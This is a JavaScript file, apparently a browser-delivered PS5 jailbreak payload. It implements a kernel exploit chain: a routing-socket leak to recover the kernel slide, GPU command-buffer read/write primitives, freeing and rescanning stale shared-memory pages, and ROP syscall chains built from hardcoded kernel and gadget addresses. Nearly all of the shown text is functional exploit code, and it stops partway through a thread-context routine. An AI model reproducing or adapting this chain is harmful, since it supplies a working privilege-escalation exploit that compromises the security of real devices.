(function () {
// TLG's Jailbreak — in-page PS5 14.10 offline chain payload.
// Runs the validated parked-thread / stale-stack chain entirely from the
// cached Guide page: routing leak, GPU stale-window setup, victim free,
// named parked threads, kprep757 (pipe2 + IPv6 UDP overlap + credential caps),
// stock elfldr-v0.28 in jitshm, then starts the AniketosHEN bootstrapper
// through the local ELF loader on 9021 and stops at HEN ready. Standalone:
// no PS5-Tools backend is required.

/* global native_context, stage_second_pass, stage_view, rop_arg_slot, RESULT_OFF, malloc, flush_beacons */

// ---------------------------------------------------------------------------
// UI and small byte helpers
// ---------------------------------------------------------------------------

function tlgUI() {
  if (document.getElementById('tlgBar')) return;
  var bar = document.createElement('div');
  bar.id = 'tlgBar';
  bar.style.cssText =
    'position:fixed;top:0;left:0;right:0;font-size:26px;line-height:1.2;color:#000;background:#fff8c0;padding:10px;z-index:2147483647';
  bar.textContent = "TLG's Jailbreak — starting";
  document.body.appendChild(bar);
  var term = document.createElement('pre');
  term.id = 'tlgTerm';
  term.style.cssText =
    'position:fixed;top:72px;left:0;right:0;bottom:0;margin:0;font-size:16px;line-height:1.25;color:#e8e8e8;background:rgba(0,0,0,0.82);padding:8px;z-index:2147483646;white-space:pre-wrap;overflow:hidden';
  document.body.appendChild(term);
}

var TLG_LINES = [];
function tlgLog(msg) {
  var s = String(msg);
  try {
    TLG_LINES.push(s);
    if (TLG_LINES.length > 14) TLG_LINES.shift();
    var term = document.getElementById('tlgTerm');
    if (term) term.textContent = TLG_LINES.join('\n');
    var bar = document.getElementById('tlgBar');
    if (bar) {
      var head = s.indexOf(']') >= 0 && s[0] === '[' ? s.slice(s.indexOf(']') + 2) : s;
      bar.textContent = "TLG's Jailbreak — " + head.slice(0, 96);
    }
    var st = document.getElementById('status');
    if (st) st.textContent = s.slice(0, 180);
  } catch (ignore_ui) {}
}

function tlgStatus(msg) {
  tlgLog(msg);
}

function u16le(u8, off) {
  return u8[off] | (u8[off + 1] << 8);
}
function u32le(u8, off) {
  return (u8[off] | (u8[off + 1] << 8) | (u8[off + 2] << 16) | (u8[off + 3] << 24)) >>> 0;
}
function u64le(u8, off) {
  var x = 0n;
  for (var i = 7; i >= 0; i--) x = (x << 8n) | BigInt(u8[off + i]);
  return x;
}
function put16le(u8, off, v) {
  v = Number(v) & 0xffff;
  u8[off] = v & 0xff;
  u8[off + 1] = (v >> 8) & 0xff;
}
function put32le(u8, off, v) {
  var x = BigInt.asUintN(32, BigInt(v));
  for (var i = 0; i < 4; i++) {
    u8[off + i] = Number(x & 0xffn);
    x >>= 8n;
  }
}
function put64le(u8, off, v) {
  var x = BigInt.asUintN(64, BigInt(v));
  for (var i = 0; i < 8; i++) {
    u8[off + i] = Number(x & 0xffn);
    x >>= 8n;
  }
}
function pack32(vals) {
  var b = new Uint8Array(vals.length * 4);
  for (var i = 0; i < vals.length; i++) put32le(b, i * 4, vals[i]);
  return b;
}
function pack64(v) {
  var b = new Uint8Array(8);
  put64le(b, 0, v);
  return b;
}
function pack64s(vals) {
  var b = new Uint8Array(vals.length * 8);
  for (var i = 0; i < vals.length; i++) put64le(b, i * 8, vals[i]);
  return b;
}
function hexFromU8(u8) {
  var s = '';
  for (var i = 0; i < u8.length; i++) s += ('0' + u8[i].toString(16)).slice(-2);
  return s;
}
function asciiHex(s) {
  var h = '';
  for (var i = 0; i < s.length; i++) h += ('0' + (s.charCodeAt(i) & 0xff).toString(16)).slice(-2);
  return h;
}
function hexs(s) {
  return asciiHex(s);
}
function hexToU8(h) {
  var b = new Uint8Array(h.length >> 1);
  for (var i = 0; i < b.length; i++) b[i] = parseInt(h.substr(i * 2, 2), 16);
  return b;
}
function bytesEqual(a, b) {
  if (!a || !b || a.length !== b.length) return false;
  for (var i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
  return true;
}
function allByte(u8, val) {
  for (var i = 0; i < u8.length; i++) if (u8[i] !== val) return false;
  return true;
}
function hex64(v) {
  return '0x' + BigInt.asUintN(64, BigInt(v)).toString(16);
}
function toSigned64(v) {
  return BigInt.asIntN(64, BigInt(v));
}
function isK(x) {
  var b = BigInt(x);
  return b >= 0xffff800000000000n && b <= 0xffffffffffffffffn;
}
function sleep(ms) {
  return new Promise(function (r) { setTimeout(r, ms); });
}
function pre(off, s) {
  return [off, asciiHex(s + String.fromCharCode(0))];
}

// ---------------------------------------------------------------------------
// Console layer: chain executor, pipe, GPU window, stage helpers
// ---------------------------------------------------------------------------

var zkO0 = Date.now();
var zkORf = 0, zkOWf = 0;
var zkOM = 0, zkOT = null, zkOB = 0;
var zkOQ = -1, zkOMa = 0n;
var zkOClean = 0;

function zkONum(v) {
  var b = BigInt(v);
  return b < 0x8000000000000000n ? b.toString() : '-' + ((b ^ 0xffffffffffffffffn) + 1n).toString();
}
function zkOHexN(v) {
  var b = BigInt(v);
  return (b < 0n ? '-' : '') + '0x' + (b < 0n ? -b : b).toString(16);
}
function zkOQB(o) {
  return BigInt(zkOB) + BigInt(zkOQ + o);
}
function zkOHex(o, n) {
  var s = '', i;
  for (i = 0; i < n; i++) s += ('0' + stage_view.getUint8(zkOQ + o + i).toString(16)).slice(-2);
  return s;
}
function zkOWh(o, h) {
  var i;
  for (i = 0; i + 1 < h.length; i += 2) stage_view.setUint8(zkOQ + o + (i >> 1), parseInt(h.substr(i, 2), 16));
}
function zkOW32(o, v) {
  stage_view.setUint32(zkOQ + o, v >>> 0, true);
}
function zkOW64(o, v) {
  var b = BigInt.asUintN(64, BigInt(v));
  stage_view.setUint32(zkOQ + o, Number(b & 0xffffffffn), true);
  stage_view.setUint32(zkOQ + o + 4, Number(b >> 32n), true);
}
function zkOR64(o) {
  return stage_view.getBigUint64(zkOQ + o, true);
}

function poc_syscall(id, args) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args || [] };
}

async function zkOPass(calls) {
  return await stage_second_pass(calls, { main: true, attach: true });
}

async function zkOGroups(gs) {
  var out = [], k, q, flat, at;
  for (k = 0; k < gs.length; k += 40) {
    flat = [];
    for (q = k; q < Math.min(k + 40, gs.length); q++) {
      at = flat.length;
      flat = flat.concat(gs[q]);
      if (gs[q].err) flat[at + 1].result = rop_arg_slot(native_context.stage, flat, at + 2, 1, RESULT_OFF);
    }
    out = out.concat(await zkOPass(flat));
  }
  return out;
}

async function zkOPipe() {
  var p = await zkOPass([poc_syscall(42, [0])]);
  zkORf = Number(p[0] & 0xffffffffn);
  zkOWf = Number((p[0] >> 32n) & 0xffffffffn);
  if (!(zkORf >= 0 && zkORf < 64 && zkOWf >= 0 && zkOWf < 64)) throw new Error('the pipe gave ' + zkONum(p[0]));
  if (zkOWf !== zkORf + 1) zkOWf = zkORf + 1;
  var chk = await zkOPass([poc_syscall(92, [zkORf, 3, 0, 0, 0, 0]), poc_syscall(92, [zkOWf, 3, 0, 0, 0, 0])]);
  if (toSigned64(chk[0]) === -1n || toSigned64(chk[1]) === -1n) throw new Error('the pipe ends are not open: ' + zkORf + ',' + zkOWf);
  return zkORf;
}

async function zkONb() {
  zkOW32(0xe00, 0xffffffff);
  var p = await zkOPass([poc_syscall(54, [zkORf, 0x4004667f, zkOQB(0xe00), 0, 0, 0])]);
  return p[0] === 0n ? stage_view.getUint32(zkOQ + 0xe00, true) : -1;
}

async function zkODrain() {
  var n = await zkONb(), k = 0;
  while (n > 0 && k < 4) {
    await zkOPass([poc_syscall(3, [zkORf, zkOQB(0x1800), Math.min(n, 1536), 0, 0, 0])]);
    k++;
    n = await zkONb();
  }
  zkOClean = n <= 0 ? 1 : 0;
  return n;
}

function zkOA(x) {
  var s = String(x);
  if (s === 'ma') return zkOMa;
  if (s.slice(0, 3) === 'ma+') return zkOMa + BigInt(s.slice(3));
  if (s === 'q') return zkOQB(0);
  if (s.slice(0, 2) === 'q+') return zkOQB(0) + BigInt(s.slice(2));
  return BigInt(s);
}
function zkOArg(x) {
  var b = BigInt.asUintN(64, zkOA(x));
  return b < 0x20000000000000n ? Number(b) : b;
}

async function zkOJob(o) {
  var gs = [], pos = [], pe = [], ppa = [], k, g, r, n, e = [], p = {}, pa = {}, pw = [], w = [], res = [], es, m, at = 0, tot = 0, off = 0, cut = 0, t0 = Date.now();
  o = o || {};
  o.c = o.c || [];
  o.e = o.e || [];
  o.pre = o.pre || [];
  o.po = o.po || [];
  o.pa = o.pa || [];
  o.wa = o.wa || [];
  if (!(o.c.length <= 120)) throw new Error('at most 120 calls a job');
  if (o.mm) {
    r = await zkOPass([poc_syscall(477, [0x30004000, o.mm[0], 3, 0x1002, 0xffffffffffffffffn, 0])]);
    if (r[0] === 0xffffffffffffffffn) throw new Error('mmap gave -1');
    zkOMa = r[0];
  }
  for (k = 0; k < o.pre.length; k++) zkOWh(o.pre[k][0], String(o.pre[k][1]));
  if (zkOClean !== 1 && !o.nd) await zkODrain();
  for (k = 0; k < o.wa.length; k++) {
    zkOWh(0x1000, String(o.wa[k][1]));
    r = await zkOPass([poc_syscall(4, [zkOWf, zkOQB(0x1000), o.wa[k][1].length >> 1, 0, 0, 0]), poc_syscall(3, [zkORf, zkOArg(o.wa[k][0]), o.wa[k][1].length >> 1, 0, 0, 0])]);
    w.push([zkONum(r[0]), zkONum(r[1])]);
  }
  es = o.e.slice(0).sort(function (a, b) { return a - b; });
  for (k = 0; k < o.c.length; k++) {
    if (o.c[k][0] === 3 && o.c[k][1].length > 0 && BigInt(zkOArg(o.c[k][1][0])) === BigInt(zkORf) && !o.nd)
      throw new Error('call ' + k + ' reads the page pipe: an empty pipe would hang the page');
    g = [poc_syscall(o.c[k][0], o.c[k][1].map(zkOArg))];
    pos.push(at);
    if (es.indexOf(k) >= 0) {
      g.err = 1;
      g.push({ address: zkOT.errno_fn, args: [], result: 0 }, poc_syscall(4, [zkOWf, 0, 4, 0, 0, 0]));
      pe.push(k);
    }
    gs.push(g);
    at += g.length;
  }
  for (k = 0; k < o.pa.length; k++) {
    tot += Number(zkOA(o.pa[k][1]));
    ppa.push(at);
    gs.push([poc_syscall(4, [zkOWf, zkOArg(o.pa[k][0]), Number(zkOA(o.pa[k][1])), 0, 0, 0])]);
    at += 1;
  }
  if (tot + 4 * pe.length > 2400) throw new Error('the job asks for ' + (tot + 4 * pe.length) + ' bytes through the pipe: limit 2400');
  zkOClean = 0;
  r = await zkOGroups(gs);
  for (k = 0; k < o.c.length; k++) res.push(zkONum(r[pos[k]]));
  for (k = 0; k < ppa.length; k++) pw.push(zkONum(r[ppa[k]]));
  if (pe.length || ppa.length) {
    n = await zkONb();
    if (n > 0) await zkOPass([poc_syscall(3, [zkORf, zkOQB(0xe10), Math.min(n, 2544), 0, 0, 0])]);
    zkOClean = 1;
    if (n > 2544) {
      cut = n - 2544;
      await zkODrain();
    }
  }
  for (k = 0; k < pe.length; k++) {
    e.push(stage_view.getInt32(zkOQ + 0xe10 + off, true));
    off += 4;
  }
  for (k = 0; k < ppa.length; k++) {
    m = Number(pw[k]);
    if (!(m >= 0)) m = 0;
    pa[String(o.pa[k][0])] = m > 0 ? zkOHex(0xe10 + off, m) : '';
    off += m;
  }
  for (k = 0; k < o.po.length; k++) p[String(o.po[k][0])] = zkOHex(o.po[k][0], o.po[k][1]);
  return { r: res, e: e, ei: pe, p: p, pa: pa, pw: pw, w: w, ma: zkOHexN(zkOMa), cut: cut, ms: Date.now() - t0 };
}

function splitRes(r) {
  var res = [], em = {}, i;
  for (i = 0; i < r.r.length; i++) res.push(BigInt(r.r[i]));
  for (i = 0; i < r.ei.length; i++) em[r.ei[i]] = r.e[i];
  return { res: res, err: em, raw: r };
}

async function jobCalls(calls, errs, extra) {
  var o = { c: calls, e: errs || [] };
  if (extra) for (var k in extra) o[k] = extra[k];
  return splitRes(await zkOJob(o));
}

// Gadget addresses the page already holds (user-space numbers).
function gadgets() {
  var t = native_context.targets;
  return {
    wrap: Number(t.syscall_wrapper),
    store: Number(t.store_rax),
    pop_rdi: Number(t.pop_rdi),
    pop_rax: Number(t.pop_rax),
    pop_rsp: Number(t.pop_rsp),
    errno_fn: Number(t.errno_fn),
  };
}

// GPU copy engine and descriptor-table window.
var F = null;

function pm4(copies) {
  var n = copies.length, b = new Uint8Array(n * 28), d = new DataView(b.buffer), i, o, s;
  for (i = 0; i < n; i++) {
    o = i * 28;
    s = copies[i];
    d.setUint32(o, 0xc0055002, true);
    d.setUint32(o + 4, 0x8c00c000, true);
    d.setUint32(o + 8, s[0] % 0x100000000, true);
    d.setUint32(o + 12, Math.floor(s[0] / 0x100000000), true);
    d.setUint32(o + 16, s[1] % 0x100000000, true);
    d.setUint32(o + 20, Math.floor(s[1] / 0x100000000), true);
    d.setUint32(o + 24, s[2], true);
  }
  return b;
}
function ibdb(n) {
  var b = new Uint8Array(16), d = new DataView(b.buffer);
  d.setUint32(0, 0xc0023f00, true);
  d.setUint32(4, F.CMD % 0x100000000, true);
  d.setUint32(8, Math.floor(F.CMD / 0x100000000), true);
  d.setUint32(12, n * 7, true);
  return b;
}
function argb(a) {
  var b = new Uint8Array(16), d = new DataView(b.buffer);
  d.setUint32(0, 0, true);
  d.setUint32(4, 1, true);
  d.setBigUint64(8, BigInt(a), true);
  return b;
}
function tsb(ns) {
  var b = new Uint8Array(16), d = new DataView(b.buffer);
  d.setBigUint64(0, 0n, true);
  d.setBigUint64(8, BigInt(ns), true);
  return b;
}
async function gpu(copies, ns) {
  var b = pm4(copies);
  var wa = [
    [F.TS, hexFromU8(tsb(ns || 100000000))],
    [F.IBD, hexFromU8(ibdb(copies.length))],
    [F.ARG, hexFromU8(argb(F.IBD))],
  ];
  for (var k = 0; k < b.length; k += 0x800) wa.push([F.CMD + k, hexFromU8(b.subarray(k, Math.min(k + 0x800, b.length)))]);
  return await zkOJob({ c: [[54, [F.gc, 0xc0108102, F.ARG, 0, 0, 0]], [240, [F.TS, 0, 0, 0, 0, 0]]], e: [0], wa: wa });
}
function bufs() {
  if (F.bufA) return;
  if (stage_view.getBigUint64(F.offPat, true) !== 0x4141414141414141n) throw new Error('the pattern buffer is not where the fill left it');
  F.bufA = F.pat;
  F.offA = F.offPat;
  F.bufB = malloc(0x4000);
  F.offB = F.bufB - Number(zkOB);
  if (F.offB + 0x4000 > 0x20000) throw new Error('no room for the second buffer');
}
async function transfer(pairs) {
  var c = [], k, r, j;
  for (k = 0; k < pairs.length; k++) {
    c.push([4, [zkOWf, pairs[k][0], pairs[k][2], 0, 0, 0]], [3, [zkORf, pairs[k][1], pairs[k][2], 0, 0, 0]]);
  }
  r = await zkOJob({ nd: 1, c: c });
  for (j = 0; j < pairs.length; j++) {
    if (Number(r.r[2 * j]) !== pairs[j][2] || Number(r.r[2 * j + 1]) !== pairs[j][2])
      throw new Error('the transfer ' + j + ' gave ' + r.r[2 * j] + ',' + r.r[2 * j + 1] + ' for ' + pairs[j][2]);
  }
  return r.r.length;
}

// User-memory reads/writes through the page's pipe (<=0x800 per pipe write).
async function pieces(addr, length) {
  var out = new Uint8Array(length), off = 0;
  while (off < length) {
    var k = Math.min(2048, length - off);
    var spec = '0x' + (BigInt(addr) + BigInt(off)).toString(16);
    var r = await zkOJob({ c: [], pa: [[spec, k]] });
    var hx = r.pa[spec];
    if (!hx) throw new Error('nothing at ' + spec + ': the read would never end');
    var b = hexToU8(hx);
    if (b.length < k) throw new Error('short pipe read at ' + spec + ': ' + b.length + '/' + k);
    out.set(b.subarray(0, k), off);
    off += k;
  }
  return out;
}
async function write_mem(addr, data) {
  if (typeof data === 'string') data = data.indexOf('0x') === 0 || /^[0-9a-fA-F]+$/.test(data) ? hexToU8(data) : hexToU8(data);
  if (!data || !data.length) return;
  var wa = [], k = 0, base = BigInt(addr);
  while (k < data.length) {
    var n = Math.min(0x800, data.length - k);
    wa.push(['0x' + (base + BigInt(k)).toString(16), hexFromU8(data.subarray(k, k + n))]);
    k += n;
  }
  var r = await zkOJob({ wa: wa });
  for (var i = 0; i < r.w.length; i++) {
    if (Number(r.w[i][0]) !== Number(r.w[i][1])) throw new Error('write_mem short at chunk ' + i + ': ' + r.w[i][0] + '/' + r.w[i][1]);
  }
}

async function peek(page, off, length) {
  if (!(length > 0 && length <= 0x8000 && off >= 0 && off + length <= 0x4000)) throw new Error('bad peek ' + page + ' +' + off + ' ' + length);
  var g = await gpu([[F.P + page * 0x4000 + off, F.SRCW, length]], 60000000);
  if (g.r[0] !== '0') throw new Error('peek ioctl ' + g.r[0] + ' errno ' + g.e);
  return await pieces(F.SRCW, length);
}
async function poke(page, off, data) {
  if (!(data.length > 0 && data.length <= 0xe000 && off >= 0 && off + data.length <= 0x4000)) throw new Error('bad poke ' + page + ' +' + off + ' ' + data.length);
  var hx = hexFromU8(data), wa = [], k;
  for (k = 0; k < hx.length; k += 0x1000) wa.push([F.SRCW + (k >> 1), hx.substr(k, 0x1000)]);
  var r = await zkOJob({ wa: wa });
  for (var i = 0; i < r.w.length; i++) {
    if (Number(r.w[i][0]) !== Number(r.w[i][1]) || Number(r.w[i][0]) !== (wa[i][1].length >> 1))
      throw new Error('poke write short: ' + JSON.stringify(r.w[i]));
  }
  var g = await gpu([[F.SRCW, F.P + page * 0x4000 + off, data.length]], 60000000);
  if (g.r[0] !== '0') throw new Error('poke ioctl ' + g.r[0] + ' errno ' + g.e);
  return r.w;
}

// ---------------------------------------------------------------------------
// chain state
// ---------------------------------------------------------------------------

var SLIDE = 0n;
var S_EXPECTED = 0n;
var RESUME = 0n;
var DORETI = 0xffffffff8045f550n;
function kfn(a) {
  return BigInt.asUintN(64, BigInt(a) + SLIDE);
}
var K_COPYOUT = 0xffffffff80460e00n;
var K_COPYIN = 0xffffffff80460eb0n;
var K_BCOPY = 0xffffffff80461810n;
var K_MEMCPY = 0xffffffff80460ce0n;
var K_BZERO = 0xffffffff80460c20n;
var K_SUBYTE = 0xffffffff804614b0n;

var ST = {
  used: [],
  fd16: { stackPages: [], tablePages: [] },
  slide: 0n,
};
var D18 = {
  run: '',
  threads: {},
  named: {},
  armed: {},
  R: 0,
  DST: 0,
  LEN: 0x1000,
  SA: 0,
  wrap: 0,
};
var KP = {};
var EL = {};

// ---------------------------------------------------------------------------
// Thread context / child chain helpers (fdlib)
// ---------------------------------------------------------------------------

function threadContext(cell, start, wrap, nr, rsp) {
  if (nr === undefined) nr = 93;
  var c = new Uint8Array(0x500);
  var fields = [
    [0x48, cell], [0x50, 0], [0x58, 0], [0x60, 0], [0x68, 0], [0x70, 0],
    [0x78, nr], [0xc0, 0x43], [0xe0, wrap], [0xf0, 0x202],
    [0xf8, rsp === undefined || rsp === null ? start : rsp],
    [0x100, 0x3b], [0x108, 0x480], [0x110, 0x10000],
  ];
  for (var i = 0; i < fields.length; i++) put64le(c, fields[i][0], fields[i][1]);
  return c;
}
function childChain(start, g) {
  var chain = [g.store, g.pop_rdi, 0, g.pop_rax, 431, g.wrap, g.pop_rsp, 0];
  chain[2] = 0;
  chain[7] = Number(start) + 6 * 8;
  var b = new Uint8Array(chain.length * 8);
  for (var i = 0; i < chain.length; i++) put64le(b, i * 8, chain[i]);
  return b;
}

// ---------------------------------------------------------------------------
// Slide leak (mja00 PF_ROUTE over-read) — slide.py
// ---------------------------------------------------------------------------

function saBytes(family, length, payload, fill) {
  var b = new Uint8Array(length);
  b[0] = length & 0xff;
  b[1] = family & 0xff;
  if (payload) b.set(payload, 2);
  if (fill) for (var k = 2 + (payload ? payload.length : 0); k < length; k++) b[k] = fill;
  return b;
}
function rtmBytes(seq) {
  var r4 = new Uint8Array([0, 0, 127, 0, 0, 1]);
  var body = new Uint8Array(16 + 0x40 + 2 + 0xfe);
  body.set(saBytes(2, 16, r4, 0), 0);
  body.set(saBytes(0, 0x40, null, 0), 16);
  body[16 + 0x40] = 0xff;
  body[16 + 0x40 + 1] = 28;
  for (var i = 16 + 0x40 + 2; i < body.length; i++) body[i] = 0xee;
  var h = new Uint8Array(0x98);
  put16le(h, 0, 0x98 + body.length);
  h[2] = 5;
  h[3] = 4;
  put16le(h, 4, 0);
  put32le(h, 6, 5);
  put16le(h, 0xc, 0x49);
  put32le(h, 0x10, seq);
  var out = new Uint8Array(h.length + body.length);
  out.set(h, 0);
  out.set(body, h.length);
  return out;
}

async function doSlide() {
  tlgLog('[SLIDE] routing leak');
  var SIG = { '0x128': 0xffffffff809e3db7n, '0x150': 0xffffffff8277d910n, '0x188': 0xffffffff83b5c310n, '0x198': 0xffffffff80d08650n };
  var offs = [0x128, 0x150, 0x188, 0x198];
  var rmm = await zkOJob({ c: [], mm: [0x20000] });
  var A = Number(BigInt(rmm.ma));
  var MSG = A + 0x8000, REP = A + 0x10000, ONE = A + 0x5000, TS = A + 0x5100;
  await write_mem(ONE, new Uint8Array([1, 0, 0, 0]));
  var ts = new Uint8Array(16);
  put64le(ts, 0, 0n);
  put64le(ts, 8, 3000000n);
  await write_mem(TS, ts);
  var m = rtmBytes(400);
  await write_mem(MSG, m);

  var q = await jobCalls([[97, [17, 3, 0, 0, 0, 0]]], [0]);
  // QQ: socket() may be refused if a previous session altered capabilities; this is a fresh page.
  var rfd = Number(q.res[0]);
  if (rfd < 0) throw new Error('routing socket refused: ' + q.raw.r[0] + ' errno ' + q.err[0]);
  tlgLog('[SLIDE] routing socket fd ' + rfd);
  q = await jobCalls([
    [133, [rfd, MSG, m.length, 0, 0, 0]],
    [240, [TS, 0, 0, 0, 0, 0]],
    [29, [rfd, REP, 0x800, 0x80, 0, 0]],
  ], [0, 2]);
  if (q.res[0] === -1n) throw new Error('sendto refused errno ' + q.err[0]);
  var rec = toSigned64(q.res[2]);
  if (rec < 0x1e0n) throw new Error('the answer is short (' + rec + '): no shift in it');
  var rep = await pieces(REP, Number(rec));
  var vals = [], slides = [];
  for (var i = 0; i < offs.length; i++) {
    vals.push(u64le(rep, offs[i]));
    slides.push(vals[i] - SIG['0x' + offs[i].toString(16)]);
  }
  var slide = slides[2];
  tlgLog('[SLIDE] shift ' + hex64(slide));
  for (i = 0; i < slides.length; i++) if (slides[i] !== slide) throw new Error('the four pointers do not name one shift: ' + slides.map(hex64).join(','));
  if (!(slide > 0n && slide < 0x80000000n && (slide & 0xffffn) === 0n)) throw new Error('not a shift a kernel base would have: ' + hex64(slide));
  var hi = vals[0] >> 32n;
  for (i = 1; i < vals.length; i++) if ((vals[i] >> 32n) !== hi) throw new Error('the four do not point into one kernel');
  if (hi !== 0xffffffffn) throw new Error('the four do not point into the kernel half');
  SLIDE = slide;
  ST.slide = slide;
  S_EXPECTED = BigInt.asUintN(64, 0xffffffff80e2f414n + slide);
  RESUME = BigInt.asUintN(64, 0xffffffff808c0f04n + slide);
  tlgLog('[SLIDE] kernel shift ' + hex64(slide) + ' OK');
}

// ---------------------------------------------------------------------------
// fd16: setup, victim, free, right, scan
// ---------------------------------------------------------------------------

async function fd16Setup() {
  tlgLog('[FD16] setup GPU window');
  F = globalThis.zkF = { G: 0x600000000, P: 0x610000000, LEN: 0x2000000, zero: -1, gc: -1, vfd: -1, room: -1 };
  var r = await zkOJob({
    c: [[5, ['q+0x100', 2, 0, 0, 0, 0]], [5, ['q+0x200', 2, 0, 0, 0, 0]], [482, [1, 2, 0, 0, 0, 0]]],
    e: [0, 1, 2],
    pre: [pre(0x100, '/dev/zero'), pre(0x200, '/dev/gc')],
  });
  F.zero = Number(r.r[0]);
  F.gc = Number(r.r[1]);
  F.room = Number(r.r[2]);
  if (F.zero < 0 || F.gc < 0 || F.room < 0) throw new Error('fd16 setup open refused ' + JSON.stringify(r.r) + ' errno ' + JSON.stringify(r.e));
  r = await zkOJob({ c: [[480, [F.room, 0x80000]], [477, [F.G, 0x80000, 0x33, 1, F.room, 0]]], e: [0, 1] });
  if (r.r[0] !== '0' || r.r[1] === '-1') throw new Error('fd16 setup room refused: ' + JSON.stringify(r.r) + ' errno ' + JSON.stringify(r.e));
  F.G = Number(r.r[1]);
  F.CMD = F.G + 0x1000;
  F.IBD = F.G + 0x100;
  F.ARG = F.G + 0x300;
  F.TS = F.G + 0x800;
  F.SRCW = F.G + 0x10000;
  F.COARSE = F.G + 0x20000;
  F.WIN = F.G + 0x30000;
  F.FULL = F.G + 0x60000;
  var pat = malloc(0x4000), po = pat - Number(zkOB), i;
  for (i = 0; i < 2048; i++) stage_view.setBigUint64(po + 8 * i, 0x4141414141414141n, true);
  F.pat = pat;
  F.offPat = po;
  tlgLog('[FD16] window room ' + hex64(F.G) + ' zero=' + F.zero + ' gc=' + F.gc);
}

async function fd16Victim() {
  tlgLog('[FD16] victim 32 MiB');
  var PAGES = 2048;
  var r = await zkOJob({ c: [[482, [1, 2, 0, 0, 0, 0]]], e: [0] });
  F.vfd = Number(r.r[0]);
  if (F.vfd < 0) throw new Error('victim shm_open refused errno ' + r.e[0]);
  r = await zkOJob({ c: [[480, [F.vfd, F.LEN]], [477, [F.P, F.LEN, 0x11, 2, F.vfd, 0]]], e: [0, 1] });
  if (r.r[0] !== '0' || r.r[1] === '-1') throw new Error('victim size/map refused: ' + JSON.stringify(r.r) + ' errno ' + JSON.stringify(r.e));
  F.P = Number(r.r[1]);
  var k, i, m;
  for (k = 0; k < PAGES; k += 120) {
    m = Math.min(120, PAGES - k);
    var c = [];
    for (i = 0; i < m; i++) c.push([4, [F.vfd, F.pat, 0x4000, 0, 0, 0]]);
    r = await zkOJob({ nd: 1, c: c });
    for (i = 0; i < m; i++) if (r.r[i] !== '16384') throw new Error('victim write short at page ' + (k + i) + ': ' + r.r[i]);
  }
  bufs();
  var total = 0;
  for (k = 0; k < PAGES; k += 256) {
    var cc = [];
    for (i = 0; i < 1024; i++) cc.push([F.P + k * 0x4000 + i * 0x1000, F.COARSE + i * 0x40, 0x40]);
    var g = await gpu(cc, 150000000);
    if (g.r[0] !== '0') throw new Error('victim touch submit ' + g.r[0] + ' errno ' + g.e);
    var pairs = [];
    for (i = 0; i < 16; i++) pairs.push([F.COARSE + i * 0x400, F.bufA + i * 0x400, 0x400]);
    await transfer(pairs);
    var sent = 0;
    for (i = 0; i < 1024; i++) {
      if (stage_view.getBigUint64(F.offA + 8 * i, true) === 0x4141414141414141n) sent++;
    }
    total += sent;
    await sleep(20);
  }
  if (total !== PAGES * 4) throw new Error('victim touch sentinels ' + total + ' != ' + (PAGES * 4));
  if (!(F.P > 0 && F.P % 0x4000 === 0 && Math.abs(F.P - F.G) >= 0x4000000)) throw new Error('victim mapping not as asked: ' + hex64(F.P));
  tlgLog('[FD16] victim mapped at ' + hex64(F.P) + ' fd=' + F.vfd);
}

async function fd16Free() {
  tlgLog('[FD16] free victim pages');
  var r = await zkOJob({ c: [[203, [F.P, F.LEN]]], e: [0] });
  if (r.r[0] !== '0') throw new Error('mlock gave ' + r.r[0] + ' errno ' + r.e[0]);
  var r1 = await zkOJob({ c: [[74, [F.P, F.LEN, 0x13]], [480, [F.vfd, 0]]], e: [0, 1] });
  if (r1.r[0] !== '0' || r1.r[1] !== '0') throw new Error('free failed: ' + JSON.stringify(r1.r) + ' errno ' + JSON.stringify(r1.e));
  tlgLog('[FD16] freed');
}

async function fd16Right() {
  var r = await zkOJob({ c: [[74, [F.P, F.LEN, 0x33]]], e: [0] });
  if (r.r[0] !== '0') throw new Error('mprotect P +GPU write refused: ' + r.r[0] + ' errno ' + r.e[0]);
}

async function fd16Scan() {
  tlgLog('[FD16] scan stale pages');
  var wrap = gadgets().wrap;
  var want = BigInt(wrap) + 5n;
  bufs();
  var b, i, j, g, c, pairs, o, hits = [], st = [];
  var PAY0 = 0x20007ffffffffffn, PAY1 = 0x40000000001fffffn;
  function Q(x) {
    return x < 0x4000
      ? stage_view.getBigUint64(F.offA + x, true)
      : stage_view.getBigUint64(F.offB + x - 0x4000, true);
  }
  for (b = 0; b < 2048; b += 512) {
    c = [];
    for (i = 0; i < 512; i++) {
      c.push([F.P + (b + i) * 0x4000, F.WIN + i * 0x40, 0x40]);
      c.push([F.P + (b + i) * 0x4000 + 0x3a18, F.WIN + 0x8000 + i * 8, 8]);
    }
    g = await gpu(c, 80000000);
    if (g.r[0] !== '0') throw new Error('scan submit gave ' + g.r[0] + ' at ' + b);
    await transfer([[F.WIN + 0x8000, F.bufA, 0x800], [F.WIN + 0x8800, F.bufA + 0x800, 0x800]]);
    for (i = 0; i < 512; i++) if (stage_view.getBigUint64(F.offA + 8 * i, true) === want) st.push(b + i);
    pairs = [];
    for (j = 0; j < 16; j++) pairs.push([F.WIN + j * 0x800, j < 8 ? F.bufA + j * 0x800 : F.bufB + (j - 8) * 0x800, 0x800]);
    await transfer(pairs);
    for (i = 0; i < 512; i++) {
      for (o = 0; o <= 6; o += 1) {
        if (Q(i * 0x40 + 8 * o) === PAY0 && Q(i * 0x40 + 8 * (o + 1)) === PAY1) {
          hits.push([b + i, o * 8]);
          break;
        }
      }
    }
    await sleep(20);
  }
  var tablePages = [];
  for (i = 0; i < hits.length; i++) if (tablePages.indexOf(hits[i][0]) < 0) tablePages.push(hits[i][0]);
  tablePages.sort(function (a, b) { return a - b; });
  ST.fd16.tablePages = tablePages;
  ST.fd16.stackPages = st;
  tlgLog('[FD16] scan: stacks=' + st.length + ' tablePages=' + tablePages.length);
}

// ---------------------------------------------------------------------------
// fd18: page context, room, naptest, tspray, whoami, arm, swake
// ---------------------------------------------------------------------------

async function pageContext(p) {
  var d = await peek(p, 0x3930, 0x4000 - 0x3930);
  var q = [], i;
  for (i = 0; i + 8 <= d.length; i += 8) q.push(u64le(d, i));
  var at = function (off) { return (off - 0x3930) >> 3; };
  var pcb = {
    r15: q[at(0x3a40)], r14: q[at(0x3a48)], r13: q[at(0x3a50)], r12: q[at(0x3a58)],
    rbp: q[at(0x3a60)], rsp: q[at(0x3a68)], rbx: q[at(0x3a70)], rip: q[at(0x3a78)],
  };
  var frame = {
